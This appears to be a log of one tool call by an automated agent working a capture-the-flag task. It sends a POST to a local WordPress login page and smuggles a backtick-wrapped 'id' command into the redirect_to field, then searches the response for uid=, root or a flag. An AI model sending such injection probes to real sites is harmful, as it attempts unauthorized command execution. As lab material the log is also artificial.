# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-9
- **Call ID**: 3EMU9pCCiRYfbkocqmeIsb2GE2S

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: wordpress_test_cookie=WP+Cookie+check'
https: auto
keyword: uid=
method: POST
post-params: log=admin&pwd=x&wp-submit=Acceder&redirect_to=http%3A%2F%2F127.0.0.1%3A32798%2Fwp-admin%2F%60id%60&testcookie=1
redirect-times: 0
regexp-match: uid=|root|www-data|flag\{
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32798/wp-login.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32798/wp-login.php)
[info] request packet (427 bytes):
POST /wp-login.php HTTP/1.1
Host: 127.0.0.1:32798
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: wordpress_test_cookie=WP+Cookie+check
Content-Type: application/x-www-form-urlencoded
Content-Length: 127

log=admin&pwd=x&wp-submit=Acceder&redirect_to=http%253A%252F%252F127.0.0.1%253A32798%252Fwp-admin%252F%2560id%2560&testcookie=1
[info] remote 127.0.0.1:32798 is open
[info] dns: 404ns, connect: 234.288µs, server: 37.926841ms, total: 39.136397ms
[info] response: HTTP/1.1 200 OK (body size: 6838)
[info] request packet [size:427] saved to /home/djx/yakit-projects/temp/http-request-4114427422.txt
[info] response packet [size:7222] saved to /home/djx/yakit-projects/temp/http-response-405033963.txt
[info] response packet too large (7222 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: uid=
[info] searching regexp pattern: uid=|root|www-data|flag\{
``````````

## STDERR

(empty)
